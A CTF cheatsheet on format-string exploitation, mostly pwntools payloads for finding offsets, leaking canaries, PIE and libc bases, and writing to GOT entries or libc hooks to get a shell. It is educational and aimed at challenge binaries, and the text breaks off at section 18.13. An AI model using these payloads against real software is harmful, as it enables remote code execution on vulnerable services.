# Format String Vulnerability — Hard CTF Pwn Cheatsheet

> `printf(user_input)` — the single most powerful bug class in pwn. ONE call gives you **arbitrary read** AND **arbitrary write** AND **stack disclosure** AND **libc/binary/canary leak** — all from one vulnerable function call. CTF reality: a format string in a heavily-mitigated binary often unlocks every other primitive.
> **Beginner path**: read §0–§4 for the model. Then §5–§7 for leak primitives. Then §8–§10 for the write primitive. Then §11 for pwntools automation. After that you can solve most FSB challenges.

---

## 0. The mental model (read this first)

Every format-string challenge has 4 walls:

1. **Sink wall** — does user input reach a format function (`printf`, `fprintf`, `sprintf`, `snprintf`, `vprintf`, `syslog`, `err`, `warn`) **as the first arg**? If yes → format string vuln.
2. **Argument-reach wall** — how many printf-arg-slots away is your input? You need this offset (often called `pos` or `N$`).
3. **Output wall** — do you see the output? In-band, blind, network, file.
4. **Defense wall** — `FORTIFY_SOURCE`, length limits, character filters (no `%`, no `n`, no `s`), `O_APPEND` on stdout, etc.

Easy CTF = wall 1 + 2 only ("just `%s`"). Hard CTF = walls 2+3+4 stacked.

### Signals it's an FSB challenge

- Source code shows `printf(user_input)` (no format spec), or `fprintf(file, user_input)`, etc.
- Binary uses `printf` directly on user-supplied string.
- Reflected input contains literal `%s` / `%x` from your input → returns formatted output.
- "Echo back your name" feature.
- Logging feature (`syslog`/`vfprintf`).
- Binary calls `__printf_chk` (fortify) — partial protection but `%n` may still work.
- Output shows weird stack contents (memory dump-like).

### Identification — quick probes

```
%x %x %x %x %x %x %x %x
%p %p %p %p %p %p %p %p
%s
AAAA %p %p %p %p %p %p %p %p %p %p %p %p
AAAA %1$p %2$p %3$p %4$p %5$p %6$p %7$p %8$p
```

Send each. If output looks like hex addresses → FSB confirmed.
If `%s` crashes → it's dereferencing a stack value as a pointer (could be NULL or invalid) — confirms FSB.

---

## 1. Background — what `printf` actually does

`printf("Hello %s, %d years old\n", name, age)` reads its format string char-by-char. On every `%`, it consumes one variadic argument from the next "slot":
- On x86_64 Linux (System V): args come from `rsi, rdx, rcx, r8, r9` (5 register args), then the stack.
- On x86 (32-bit cdecl): args all from stack after the format string.

If user controls the format string and there ARE NO variadic args provided (e.g., `printf(user_input)` not `printf("%s", user_input)`), printf reads whatever is in those registers/stack — i.e., **whatever's already on the stack from prior function calls** = LEAK.

### 1.1 64-bit argument flow

```
printf(fmt)              # only fmt is set; rdi = fmt
  ↓
internally reads:
  %1$x → rsi  (whatever's there from caller)
  %2$x → rdx
  %3$x → rcx
  %4$x → r8
  %5$x → r9
  %6$x → [rsp + 0]
  %7$x → [rsp + 8]
  %8$x → [rsp + 16]
  ...
```

So the FIRST 5 specifiers read REGISTERS (often garbage / leftover from earlier code), and from the 6th onwards you're reading the actual stack.

### 1.2 32-bit argument flow

All args from the stack:
```
%1$x → [esp + 4]
%2$x → [esp + 8]
%3$x → [esp + 12]
...
```

Far simpler. Your input lives somewhere on the stack — find its offset, and you can use it as an arbitrary pointer.

### 1.3 Why `%s` is the magic specifier

`%s` says "treat this arg as a `char*` and print until NULL". So `%5$s` says "go to the 5th arg, treat it as a pointer, dereference it, print the C-string there".

**If you control the 5th arg (because YOUR input is at offset 5)**, then `%5$s` becomes "print the string at the address YOU put in the 5th slot" → arbitrary read.

### 1.4 Why `%n` is the magic write specifier

`%n` says "store the number of bytes printed so far into the int* at this arg". So `%5$n` writes "count of bytes printed" into the pointer at the 5th slot.

By controlling the count (via padding) AND the pointer (via your input) → **arbitrary write of any 4-byte value**.

---

## 2. Format specifier reference

| Specifier | Meaning | Use in pwn |
|---|---|---|
| `%d`/`%i` | signed decimal int | rare |
| `%u` | unsigned decimal int | rare |
| `%x`/`%X` | hex (lower/upper) | **leak 4 bytes from stack** |
| `%p` | pointer (hex with 0x prefix) | **leak 8 bytes (64-bit)** — cleanest leak |
| `%s` | C-string at pointer | **arbitrary read** |
| `%c` | single char (width specifier sets count!) | bulk byte counter for `%n` |
| `%n` | store byte count into `int*` | **arbitrary 4-byte write** |
| `%hn` | store byte count into `short*` (2 bytes) | **2-byte write** |
| `%hhn` | store byte count into `char*` (1 byte) | **1-byte write** |
| `%ln` | store into `long*` (8 bytes 64-bit) | **8-byte write** (large counter required) |
| `%lln` | same | usually equivalent |
| `%N$<spec>` | positional — read N-th arg | **direct addressing of stack slots** |
| `%<W>x` | hex with width padding W | combine for `%n` byte counter |
| `%<W>c` | char repeated W times | **best counter for `%n`** |
| `%.<P>s` | string with precision (max chars) | partial leak |
| `%-Wx` | left-justified | rare |
| `%+d` | force sign | useless |

### 2.1 Critical insight on width

`%500c` prints 500 chars of padding → byte count is 500 (great for `%n`).
`%500x` prints "0000...0000" (padded hex) → same count. Either works; `%c` is more compact in payload.

You can use `%<N>c` to make `%n` write any value: `%65535c%n` writes 65535.

---

## 3. Identification & detection — the offset hunt

### 3.1 The offset (the critical number)

"Offset" = which argument slot your input lands in. Once you know it, every other trick follows.

```
For a 64-bit binary:
  payload = b"AAAABBBB" + b" %1$p %2$p %3$p %4$p %5$p %6$p %7$p %8$p %9$p %10$p"
```

Send → look for `AAAABBBB` in hex (`0x4242424241414141`) — its position N tells you `%N$s` would dereference it.

Example output:
```
0x7f... 0x7f... 0x0 (nil) 0x4141414142424242 0x...
```

That's at the 4th `%p` → offset = 4. But wait — the AAAABBBB itself is in the format string buffer, which lives on the stack. The number you want is the position where YOU appear.

### 3.2 Cleaner offset finding

Use a UNIQUE marker:

```python
payload = b"AAAA"           # 32-bit
# or
payload = b"AAAAAAAA"        # 64-bit
payload += b".%p" * 20
```

Send. Find `0x41414141` (or `0x4141414141414141`) in output. Its index = offset.

### 3.3 Alignment trap (64-bit)

In 64-bit, your format string is at some offset, but the string buffer might be at a non-aligned offset (8-byte aligned addresses are read). If your input starts at, say, byte 4 of an 8-byte chunk, the chunk before will be garbage + first 4 bytes of your input.

**Common trick**: Use `AAAAAAAA` (8 bytes) plus length-correction padding to align your "address payload" cleanly.

Example:
```python
# Test: input = "abcd" + "%p"*20
# Output shows your "abcd" combined with prior bytes as a single 8-byte read.
# Solution: pad with 4 more bytes if mid-word.
```

### 3.4 Stack-position detection script

```python
from pwn import *
context.binary = elf = ELF('./chal')

for off in range(1, 30):
    io = process('./chal')
    io.sendlineafter(b'> ', f'AAAABBBB %{off}$p'.encode())
    line = io.recvline().decode()
    if '4141414142424242' in line.lower():     # 64-bit
        print(f'OFFSET = {off}')
        break
    if '41414141' in line:                      # 32-bit
        print(f'OFFSET = {off}')
        break
    io.close()
```

### 3.5 pwntools FmtStr class

```python
from pwn import *

def exec_fmt(payload):
    io = process('./chal')
    io.sendline(payload)
    return io.recvall()

fmt = FmtStr(execute_fmt=exec_fmt)
print(fmt.offset)                              # auto-detected offset
```

---

## 4. Walking the stack — what you can see

Once you have the offset, leak everything:

```python
payload = b'.%p' * 50
io.sendline(payload)
output = io.recvline().decode()
values = output.split('.')[1:]                 # ['(nil)', '0x7f...', ...]
for i, v in enumerate(values):
    print(f'{i+1}: {v}')
```

You'll see:
- **libc addresses** (`0x7f...`) — leak libc base.
- **stack addresses** (`0x7fff...`) — leak stack base.
- **binary addresses** (`0x55...` if PIE, or `0x40...` if not) — leak binary base.
- **strings** (e.g., your own AAAA pattern) — find your offset.
- **canary** (`0x???????????????00` — last byte is `00`) — leak stack canary.
- **NULLs** (`(nil)` or `0x0`) — uninteresting.

### 4.1 Identifying values

```
0x7f...                              libc / mmap region
0x7ffff... or 0x7fff...              stack
0x55...                              PIE binary (typical)
0x56...                              PIE binary (occasionally)
0x40...                              non-PIE binary
0x???????????????00                  likely canary (ends in 00)
0x...                                small value, likely int or address-of
(nil) or 0x0                         NULL — uninteresting
```

### 4.2 Leak example session

```
$ payload = b"%1$p.%2$p.%3$p.%4$p.%5$p.%6$p.%7$p.%8$p.%9$p.%10$p"
$ output: 0x7ffd1234.0x0.0x1.0x7f01abc12345.0xd34dbeef00.0x4141414141414141.(nil).0x55555555489a.0x7ffd5678.0x7fff9abc
```

Reading:
- Slot 1: `0x7ffd1234` — stack pointer
- Slot 2: `0x0` — NULL
- Slot 3: `0x1` — small int
- Slot 4: `0x7f01abc12345` — libc address (start with `0x7f`)
- Slot 5: `0xd34dbeef00` — looks like canary (last byte 00)
- Slot 6: `0x4141414141414141` — that's our payload → offset = 6
- Slot 7: NULL
- Slot 8: `0x55555555489a` — PIE binary address
- ...

Once you know the binary's base, libc base, and canary — game on.

---

## 5. Computing leaks into useful addresses

### 5.1 Libc base from leaked libc address

You leaked, say, `0x7f01abc12345`. Now you need to know which function/symbol that is.

```python
# If you have the libc:
libc = ELF('./libc.so.6')

# Try various symbols:
for sym in ['puts', '__libc_start_main', 'printf', '_IO_2_1_stdout_', 'environ']:
    candidate_base = leak - libc.symbols[sym]
    print(f'If leak is {sym}: libc_base = {hex(candidate_base)}')

# Real libc bases end in 0x000 (page-aligned).
# Whichever symbol gives a sensible address ending in 0x000 is correct.
```

### 5.2 Identify libc when you don't have it

```bash
# Use libc-database (online: libc.rip)
curl -X POST 'https://libc.rip/api/find' \
  -d '{"symbols":{"printf":"7f01abc12345","puts":"7f01abcdef00"}}' \
  -H 'Content-Type: application/json'
```

Or local copy of libc-database.

### 5.3 Binary base from leaked binary address

If PIE-enabled and you leaked a code pointer:

```python
elf = ELF('./chal')
# Suppose leaked value is 0x55555555489a, and the binary offset 0x89a is in main():
elf.address = leak - 0x89a
log.success(f'binary base: {hex(elf.address)}')
# Now elf.symbols['win'] gives absolute address
```

Find the offset: in gdb, `disas <leaked-function>` and see which instruction is at the leaked address.

### 5.4 Stack base / canary

Stack leaks let you compute the address of stack variables (useful for "stack pivot" or "write to stack" attacks).

Canary: `0x????????????????00` — keep this; you'll use it later if there's a BoF nearby.

```python
canary = int(slots[4], 16)
log.info(f'canary: {hex(canary)}')
```

### 5.5 environ trick — libc → stack

`environ` is a libc symbol pointing into the stack (the env-vars region). Leak `environ` (libc symbol) gives you a stack address.

```python
environ = libc.address + libc.symbols['environ']
# But to leak it, do %s on environ:
payload = b'%6$s'.ljust(0x10, b'A') + p64(environ)
# (assumes offset is 6 and your input position is right after a 0x10-padded prefix)
```

---

## 6. Arbitrary read with `%s`

`%s` says "dereference this arg, print until null". If the arg is YOUR input, you choose the address.

### 6.1 The basic chain

```python
target = elf.got['puts']                        # GOT entry of puts
# Send payload with target address followed by %N$s
offset = 6
payload = b'%' + str(offset).encode() + b'$s'   # = b'%6$s'
payload = payload.ljust(8, b'A')                 # pad to 8-byte aligned
payload += p64(target)                           # the address %6$s will dereference

io.sendline(payload)
leak = u64(io.recv(6).ljust(8, b'\x00'))
log.success(f'puts @ {hex(leak)}')
libc.address = leak - libc.symbols['puts']
```

Wait — there's a subtle issue. The payload starts with `%6$s`. The target address is at the *end* of the payload. Where is your input on the stack?

If your full input lands starting at offset 6, then:
- `%6$s` dereferences the 8 bytes starting at the start of your input = the bytes of `%6$s` themselves (not the target).
- The target address is later in your input, at offset 6 + (its position in your input / 8).

You need:
```
payload = (the format string %N$s)  + padding  + (target address)
            ↑                                    ↑
            offset N points HERE                Actually points here
```

So if your input starts at offset 6, the FORMAT string `%N$s` takes part of offset 6, and the target address comes at offset 7 or 8 (depending on padding). Use:

```python
offset = 8                                       # next aligned slot
payload = f'%{offset}$s'.encode().ljust(8, b'A') + p64(target)
```

Some experimentation needed. The pwntools `FmtStr` class hides this complexity.

### 6.2 The "rebase" technique

Put address at the FRONT, format at the BACK:

```python
# Address first, then format
payload = p64(target) + b'%6$s'                  # offset = 6 because target is in 1st slot of input

# But: p64(target) may contain null bytes → printf STOPS at null!
```

**Problem**: 64-bit addresses contain `\x00` bytes (e.g., `0x404020` = `\x20\x40\x40\x00\x00\x00\x00\x00`). `printf` terminates at the null.

**Solution**: put address at the END:

```python
# Format first, target last
payload = b'%6$saaaa' + p64(target)              # adjust 'aaaa' for alignment so target lands at slot 6
```

Pad until the target is at an 8-byte boundary AND at the right slot.

### 6.3 32-bit (no null-byte issue for `0x0804????`)

```python
target = elf.got['puts']
payload = p32(target) + b'%6$s'                  # easy — 32-bit addresses usually don't have null in middle
```

### 6.4 String leak loop

```python
def leak_addr(addr, offset=6):
    payload = f'%{offset}$saaaa'.encode().ljust(8, b'A') + p64(addr)
    io.sendline(payload)
    return io.recvuntil(b'aaaa', drop=True)

puts_leak = u64(leak_addr(elf.got['puts']).ljust(8, b'\x00'))
read_leak = u64(leak_addr(elf.got['read']).ljust(8, b'\x00'))
```

---

## 7. Leak canary, PIE, libc — all in one shot

### 7.1 Mass-leak payload

```python
payload = b'|'.join(f'%{i}$p'.encode() for i in range(1, 30))
io.sendline(payload)
slots = io.recvline().decode().strip().split('|')
for i, v in enumerate(slots, 1):
    print(f'%{i}$p = {v}')
```

### 7.2 Identifying each leaked address type

Run, identify each by prefix:
- `0x7f` → libc/mmap
- `0x7fff` → stack
- `0x55` → PIE binary
- `0x...00` → canary (last byte 0)
- `0x4141...` → your input → offset

### 7.3 Programmatic identification

```python
def classify(val):
    if val == 0: return 'NULL'
    if val == 0x4141414141414141: return 'INPUT_AAA'
    if val >> 40 == 0x7f: return 'libc/mmap'
    if val >> 40 == 0x7ffd or val >> 40 == 0x7ffe or val >> 40 == 0x7fff: return 'stack'
    if val >> 40 == 0x55 or val >> 40 == 0x56: return 'PIE binary'
    if val & 0xff == 0 and val >> 56 == 0: return 'maybe canary'
    return 'unknown'

for i, v in enumerate(slots, 1):
    try: vi = int(v, 16)
    except: continue
    print(f'{i}: {hex(vi)} → {classify(vi)}')
```

---

## 8. The `%n` write primitive

`%n` says "write the byte count printed so far into the `int*` at this arg".

### 8.1 Basic write

If your input is at offset 6, and your address is at offset 6:

```python
target = elf.got['puts']
value  = 0x4141                                  # want to write 0x4141 (16705) bytes
# Make printf print 0x4141 bytes first
payload = b'%16705c%6$n'                         # print 16705 padding chars, then %n
payload = payload.ljust(N, b'A')                 # pad to where target lands
payload += p64(target)
```

But printing 16705 chars is annoying. Use width on `%c` or `%x`:

```python
payload = b'%' + str(value).encode() + b'c'      # %16705c — prints 16705 chars (1 char repeated)
payload += b'%6$n'                                # writes 16705 to *((int*)arg_6)
```

### 8.2 The problem with large values

`%4000000000c` prints 4 billion characters. That's:
- Slow.
- May exceed buffer/transmission size.

**Solution**: write **2-byte chunks** using `%hn` instead of full 4 bytes:

```python
# Write the value 0x12345678 to address ADDR
# Split: 0x5678 to ADDR, 0x1234 to ADDR+2

# Step 1: print 0x5678 chars, %hn at ADDR
payload  = b'%' + str(0x5678).encode() + b'c'
payload += b'%6$hn'

# But we have 2 writes — need 2 %n calls. The byte count must INCREASE between them.
```

### 8.3 Multi-write with increasing counter

You print byte counter goes UP only. To write smaller value second, you can't UNDO. Trick: order the writes from smallest target-value to largest.

For value `0x12345678`:
- Lower half `0x5678` (decimal 22136) → write to ADDR.
- Upper half `0x1234` (decimal 4660) → smaller. Write FIRST.

```
Need to write 0x1234 = 4660 first.
Padding chars so far: 4660 (printed)
%hn writes 4660 to ADDR+2.

Then need byte count to be 0x5678 = 22136 for next write.
Need (22136 - 4660) = 17476 more chars.
Pad 17476 chars, then %hn at ADDR.
```

```python
payload  = b'%4660c%6$hn'                        # writes 0x1234 to ADDR+2
payload += b'%17476c%7$hn'                       # writes 0x5678 to ADDR
# Plus padding so ADDR is at offset 6 (slot containing pointer)
# And ADDR+2 is at offset 7
payload = payload.ljust(N, b'A')
payload += p64(addr) + p64(addr + 2)
```

This pattern is universal but tedious. **pwntools auto-generates** these. See §11.

### 8.4 Byte-by-byte writes with `%hhn`

`%hhn` writes 1 byte. Slower (more `%n` calls) but each chunk is small (max 0xff).

```python
# Write 0xdeadbeefcafebabe — 8 bytes, 8 %hhn calls.
# Sort by target byte value ascending: 0x0a, 0x0d, 0xbe, 0xbe, 0xca, 0xde, 0xef, 0xba (in target order)
```

For each byte, increment counter by `delta` and `%hhn`. Total chars = max byte value (often <0x100, so payload is short).

---

## 9. Common write targets

### 9.1 GOT overwrite — pre-Full-RELRO

```python
# Overwrite puts@got with system
# When app next calls puts(x), it actually calls system(x)
fmtstr_payload(offset, {elf.got['puts']: libc.symbols['system']})
```

Then send `/bin/sh` as the next thing to be `puts`'d (e.g., add a note named `/bin/sh`).

### 9.2 Return address (when paired with stack location knowledge)

```python
# You leaked stack address; saved RIP is at known offset from there.
saved_rip = stack_leak - 0x80
fmtstr_payload(offset, {saved_rip: elf.symbols['win']})
```

But: stack canary will catch this if there is one. Bypass by overwriting one byte at a time (no overflow) — `%hhn` writes don't trip canary because they're targeted writes, not buffer overflow.

### 9.3 `__malloc_hook` / `__free_hook` (pre-glibc 2.34)

```python
fmtstr_payload(offset, {libc.symbols['__free_hook']: libc.symbols['system']})
# Then trigger free of "/bin/sh"
```

### 9.4 `__exit_funcs` (post-glibc 2.34, PTR_MANGLE'd)

Same idea as heap challenges, but FSB primitive instead of tcache.

### 9.5 Function pointer / vtable

If app stores a function pointer somewhere known (e.g., `notes[0].cleanup_func`), overwrite.

### 9.6 Variable in .bss

`is_admin` flag, role string, etc. Direct logic bypass.

---

## 10. The 32-bit vs 64-bit calculus

### 10.1 32-bit (cdecl)

- All args on stack.
- Your input at offset N means: position N from `esp+4`.
- 4-byte writes via `%n` are natural.
- Pointers are 4 bytes — no embedded nulls in typical address.
- **Easier**.

### 10.2 64-bit (System V)

- Register args (5) before stack args.
- Pointers are 8 bytes → contain `\x00` bytes.
- `%ln` for 8-byte write needs HUGE counter (impractical).
- Use `%hn` (2-byte chunks × 4) or `%hhn` (1-byte × 8) instead.
- Address-at-end-of-payload trick to avoid null-terminating early.

### 10.3 Putting addresses at the END

```python
# 64-bit safe pattern:
payload  = b'%4660c%6$hn'    # write commands
payload += b'%17476c%7$hn'
payload = payload.ljust((8 - len(payload) % 8) % 8, b'A')   # align to 8
payload += p64(addr + 2) + p64(addr)
```

Now `addr+2` and `addr` are at the end (and at slots 6 and 7 respectively, if the alignment worked out).

---

## 11. pwntools `fmtstr_payload` — auto-generation

The function does all the messy math for you.

```python
from pwn import *
context.binary = elf = ELF('./chal')

# After finding offset = 6:
offset = 6
writes = {elf.got['puts']: 0xdeadbeef}            # write 0xdeadbeef to puts@got
payload = fmtstr_payload(offset, writes)

io.sendline(payload)
```

Multiple writes:
```python
writes = {
    elf.got['puts']: libc.symbols['system'],
    elf.got['__stack_chk_fail']: elf.symbols['main'],
}
payload = fmtstr_payload(offset, writes)
```

Options:
```python
fmtstr_payload(offset, writes,
    write_size='byte',                # 'byte' (hhn), 'short' (hn), 'int' (n)
    numbwritten=0,                    # bytes already printed before payload
    badbytes='\x00')                  # bytes to avoid
)
```

### 11.1 `FmtStr` class — full automation

```python
def exec_fmt(payload):
    p = process('./chal')
    p.sendline(payload)
    out = p.recvall(timeout=2)
    p.close()
    return out

fmt = FmtStr(execute_fmt=exec_fmt)
print(f'offset = {fmt.offset}')
fmt.write(elf.got['puts'], libc.symbols['system'])
fmt.execute_writes()
```

Less control but works when the binary lets you send multiple format strings (e.g., in a loop).

---

## 12. Bypassing format string filters

### 12.1 `%` is blocked

If the app does `if ('%' in input) reject;`, you're stuck. But some apps:
- Check before HTML/URL decoding → encode `%` as `%25`.
- Check only specific specifiers → use unfamiliar ones (`%n` blocked but `%hn` or `%ln` allowed).

### 12.2 `%n` is blocked (FORTIFY_SOURCE)

`_FORTIFY_SOURCE` replaces format functions with `__printf_chk` etc. These reject `%n` to a writable address (for non-rodata format strings).

**Bypass:**
- Read-only / leak-only attack still works (%s, %x, %p).
- Use `%n` with format string in `.rodata` (rare — usually the bug is `printf(user_str)` not `printf("%s%n", ...)`).
- Use **`%S`** (uppercase S — long-char string)? Not really.
- Combine FSB with another bug.

### 12.3 Length limit

Use shorter specifiers. `%500c` is short. Long counters dominate length. `%hhn` × 8 may exceed the limit; consider partial-overwrite (e.g., only the lowest 2 bytes of an address — `%hn` × 1).

### 12.4 Specific specifiers blocked

Substitutions:
- `%n` blocked → try `%hn`, `%hhn`, `%ln`, `%lln`.
- `%s` blocked → still leak via `%p` then compute.
- `%p` blocked → use `%x` (4 bytes at a time on 64-bit means you need 2 `%x` per address).

### 12.5 Newline / space restriction

`printf` doesn't care about whitespace in format string — but app-level prompt may.

### 12.6 Filtered input

Some challenges replace `%` with space. Bypass by using `\x25` (the hex of `%`) — works in:
- Source that uses raw C strings.
- Anywhere C parses backslash escapes.

---

## 13. Multi-stage FSB chains

When one FSB call isn't enough — e.g., one to leak, one to write, then jump.

### 13.1 Pattern

```python
io = process('./chal')

# Loop where printf is called repeatedly:
def fmt(payload):
    io.sendlineafter(b'> ', payload)
    return io.recvline()

# Stage 1: leak libc
leak_libc = fmt(b'%6$p')
libc.address = ... 

# Stage 2: leak canary
canary = ...

# Stage 3: overwrite GOT
payload = fmtstr_payload(6, {elf.got['exit']: libc.symbols['system']})
fmt(payload)

# Stage 4: trigger
io.sendline(b'exit')   # or whatever triggers exit() which now is system()
```

### 13.2 If only one format-string call exists

Pack the leak AND the write into the SAME payload — leak first part, write second.

```python
# %p for leak, then %hhn for write
payload  = b'%6$p|%2345c%7$hhn|%2345c%8$hhn|...'
payload  = payload.ljust(N, b'A')
payload += p64(target_byte1) + p64(target_byte2) + ...
```

Output gives you the leak, the writes happen as a side effect.

---

## 14. Format string in non-`printf` contexts

### 14.1 `fprintf(file, user_input)`

Same vuln. Output goes to file/socket instead of stdout — adjust your `io.recv*`.

### 14.2 `sprintf(buf, user_input)`

Writes formatted output to `buf`. Doesn't print to you. But:
- If buf overflows → stack BoF chain.
- If buf is later printed → indirect output.
- `%s` still works → you can write data to buf via the formatting.

### 14.3 `snprintf(buf, n, user_input)`

Same as sprintf but bounded. Counter is still accurate even if output truncated → `%n` still works.

### 14.4 `syslog(LOG_INFO, user_input)`

Format string vuln in logging code. Output goes to /var/log/. Less common but real.

### 14.5 `err()`, `warn()`, `errx()`, `warnx()` (BSD libc)

Same family. Vulnerable when user input is the format arg.

### 14.6 `setproctitle()` (older Linux)

Sets argv[0] from format string. Historical.

### 14.7 `vfprintf` / `vprintf` / `vsprintf`

Variadic versions — vuln is the same.

### 14.8 `dprintf(fd, user_input)`

Like fprintf but writes to fd directly.

### 14.9 Cross-language

- **Python**: `print(user_input)` is safe; `("Hello %s" % user_input)` is safe (Python's `%` formatting is restricted). But `f"{user_input}"` with eval-able code is `eval` injection, not FSB.
- **C++**: `printf` still vulnerable. `cout << user_input` is safe.
- **Go**: `fmt.Printf(user_input)` IS vulnerable.
- **Rust**: macros like `println!` require static format strings → safe by default.

---

## 15. Recent CTF FSB archetypes (2023–2026)

| Pattern | Setup | Win |
|---|---|---|
| **`printf(name)` + UAF in loop** | menu allows multiple printf calls | leak libc → write GOT → shell |
| **Single `printf(name)` no loop** | one-shot exploit | pack leak + write in same payload |
| **`fprintf(log_file, user)` to file** | logging server | leak via reading log file |
| **Format string in error handler** | only triggered on crash | trigger crash with secondary bug |
| **FSB + canary leak + ret2libc** | full mitigations | FSB leaks canary → BoF with canary → ROP |
| **FSB + heap UAF** | combined bugs | FSB for libc leak, heap for write primitive |
| **`%n` blocked (FORTIFY)** | partial protection | use FSB for read-only attacks; chain other |
| **PIE leak via FSB only** | no other leak | read return address from stack via %p |
| **FSB → overwrite `__stack_chk_fail`** | redirect canary-fail to `main` | brute-force canary via repeated fails |
| **Tiny format string buffer (16 bytes)** | very limited | clever positional addressing |
| **FSB on 32-bit with no PIE** | classical | GOT overwrite with one `%n` |
| **FSB + ASLR on 64-bit** | modern CTF | leak first, then write |
| **`sprintf` to stack buffer** | sprintf vuln | overwrite saved RIP via writes |
| **`syslog` FSB** | network service logs to syslog | partial output via DoS-ed log line |
| **FSB with badbytes (filter on \\x00)** | filtered output | adjust write_size, address layout |
| **FSB chain → setcontext gadget** | post-2.34 | write rdx + RIP via FSB → setcontext → ORW |
| **`%c` width abused for huge sleep** | timing oracle | %4000000c → blocks → time leak |
| **Go `fmt.Printf` FSB** | Go binary | similar to C |
| **Format string in shell wrapper** | bash printf vuln | rare but real |
| **Leak via `%s` of stack canary itself** | gadgety chain | print canary as if it were a string |

---

## 16. Decision tree (top-down per challenge)

```
1. Identify the FSB sink: is user input the FIRST arg to printf/fprintf/etc.?
   ├─ YES → FSB. Proceed.
   └─ NO  → not FSB.

2. Find offset:
   send "AAAAAAAA.%1$p.%2$p.%3$p...%20$p" → find 0x4141414141414141 → that index = offset.

3. Mass-leak (one shot):
   send "%1$p|%2$p|%3$p|...|%20$p" → identify libc / canary / PIE / stack values.

4. Compute bases:
   libc.address = leaked_libc - libc.symbols['known_func']
   elf.address  = leaked_pie  - 0x???
   canary       = leaked_canary_value

5. Want arbitrary read?
   payload = b'%<offset>$s' + padding + p64(target_addr)
   (Careful with null bytes in target_addr.)

6. Want arbitrary write?
   ├─ Use pwntools: fmtstr_payload(offset, {target: value})
   └─ Manual: %<bytes>c%<offset>$hn for each chunk

7. Pick write target:
   ├─ No Full RELRO → GOT entry (overwrite puts/exit to system)
   ├─ Full RELRO, glibc < 2.34 → __free_hook / __malloc_hook
   ├─ Full RELRO, glibc ≥ 2.34 → __exit_funcs (with leaked PTR_MANGLE guard)
   ├─ Stack leak available → saved RIP (one-byte writes to avoid canary)
   └─ Custom function ptr in .bss/.data → direct

8. Trigger:
   ├─ Next puts/printf call (GOT) → arg of that call becomes system's arg
   ├─ Next free (free_hook) → arg becomes system's arg
   ├─ Program exit → __exit_funcs runs
   └─ Next call of overwritten function pointer
```

---

## 17. Defense → bypass quick map

| Defense | Bypass |
|---|---|
| `_FORTIFY_SOURCE` blocks `%n` to writable | Use FSB for read-only attacks; combine with BoF |
| Input filter on `%` | URL-decode if pre-decoded; encode as `\\x25` if source-parsed |
| Filter `%n` literal | Use `%hn`, `%hhn`, `%ln` |
| Filter `n` after `%` | Get creative with width: `% n` (with embedded space — usually rejected) |
| Length limit | Shorter chunks (`%hn` instead of `%n` allows smaller width values) |
| Full RELRO | Don't target GOT; use libc hooks / `__exit_funcs` / function pointers |
| ASLR | Leak first |
| Stack canary | Overwrite via FSB without overflowing (FSB writes targeted, not linear) |
| Single FSB shot | Pack leak + write into same payload |
| Output only first N bytes | Use multiple `%s` with offsets to get longer chunks |
| `printf_chk` (fortify) | Read-only attacks work; for write, find a non-chk variant in libc |

---

## 18. Payload library (copy-paste)

### 18.1 Detection / offset find

```python
io.sendline(b'AAAAAAAA.' + b'.'.join(f'%{i}$p'.encode() for i in range(1, 30)))
out = io.recvline().decode()
for i, v in enumerate(out.split('.'), 0):
    print(f'{i}: {v}')
# Find which slot holds 0x4141414141414141 → offset
```

### 18.2 Universal mass-leak

```python
payload = b'%' + b'$p|%'.join(str(i).encode() for i in range(1, 30)) + b'$p'
io.sendline(payload)
slots = io.recvline().decode().split('|')
```

### 18.3 Arbitrary read

```python
def fsb_read(addr, offset=6):
    payload = f'%{offset}$saaaa'.encode().ljust(8, b'A') + p64(addr)
    io.sendline(payload)
    return io.recvuntil(b'aaaa', drop=True)

leaked = u64(fsb_read(elf.got['puts']).ljust(8, b'\x00'))
```

### 18.4 pwntools arbitrary write

```python
offset = 6
payload = fmtstr_payload(offset, {elf.got['puts']: libc.symbols['system']})
io.sendline(payload)
io.sendline(b'/bin/sh\x00')                       # next puts() call gets this as arg
```

### 18.5 Multi-write (manual)

```python
addr_low  = elf.got['exit']
addr_high = elf.got['exit'] + 2

# Want to write 0x1234 to addr_high and 0x5678 to addr_low
val_high  = 0x1234       # printed 4660 chars
val_low   = 0x5678       # printed 22136 chars

# Pad to make printf char counter exact
delta1 = val_high                                   # 4660
delta2 = val_low - val_high                         # 22136 - 4660 = 17476

payload  = f'%{delta1}c%6$hn'.encode()
payload += f'%{delta2}c%7$hn'.encode()
payload  = payload.ljust(0x30, b'A')                # adjust so addr_high lands at slot 6
payload += p64(addr_high) + p64(addr_low)
```

### 18.6 Leak canary

```python
payload = b'%17$p'                                  # adjust offset
io.sendline(payload)
canary = int(io.recvline().strip(), 16)
log.success(f'canary: {hex(canary)}')
```

### 18.7 Leak PIE binary base

```python
payload = b'%19$p'                                  # offset to a return address on stack
io.sendline(payload)
leak = int(io.recvline().strip(), 16)
elf.address = leak - 0x???                          # known offset from gdb
log.success(f'binary: {hex(elf.address)}')
```

### 18.8 Leak libc

```python
payload = b'%29$p'                                  # offset to __libc_start_main+xxx
io.sendline(payload)
leak = int(io.recvline().strip(), 16)
libc.address = leak - 0xea
log.success(f'libc: {hex(libc.address)}')
```

### 18.9 One-shot leak + write payload

```python
# Single FSB call: leak %5$p and write to GOT in same payload
offset_leak  = 5
offset_write = 8
target_addr  = elf.got['puts']
target_val   = libc.symbols['system']

writes = {target_addr: target_val}
prepay = b'LEAK:%5$p|'                              # leak comes first
prepay_chars = len(prepay)                          # 9 chars
payload  = prepay + fmtstr_payload(offset_write, writes, numbwritten=prepay_chars)
io.sendline(payload)
print(io.recvline())                                # contains LEAK:0x...
```

### 18.10 Get shell via GOT overwrite

```python
# Pre-Full-RELRO
payload = fmtstr_payload(offset, {elf.got['puts']: elf.plt['system']})  # if system in PLT
# Or: {elf.got['puts']: libc.symbols['system']}  (need libc leak)
io.sendline(payload)
# Now any call to puts(x) becomes system(x)
io.sendline(b'/bin/sh\x00')
io.interactive()
```

### 18.11 Overwrite `__free_hook` via FSB

```python
# pre-2.34
payload = fmtstr_payload(offset, {libc.symbols['__free_hook']: libc.symbols['system']})
io.sendline(payload)
# trigger any free that passes "/bin/sh"
```

### 18.12 Overwrite one byte of `__stack_chk_fail` → infinite loop

```python
# Redirect __stack_chk_fail to main → can keep brute-forcing canary
payload = fmtstr_payload(offset, {elf.got['__stack_chk_fail']: elf.symbols['main']}, write_size='byte')
```

### 18.13 Walk stack — char-by-char read of canary

```python
# When you found canary at offset 17, leak each byte:
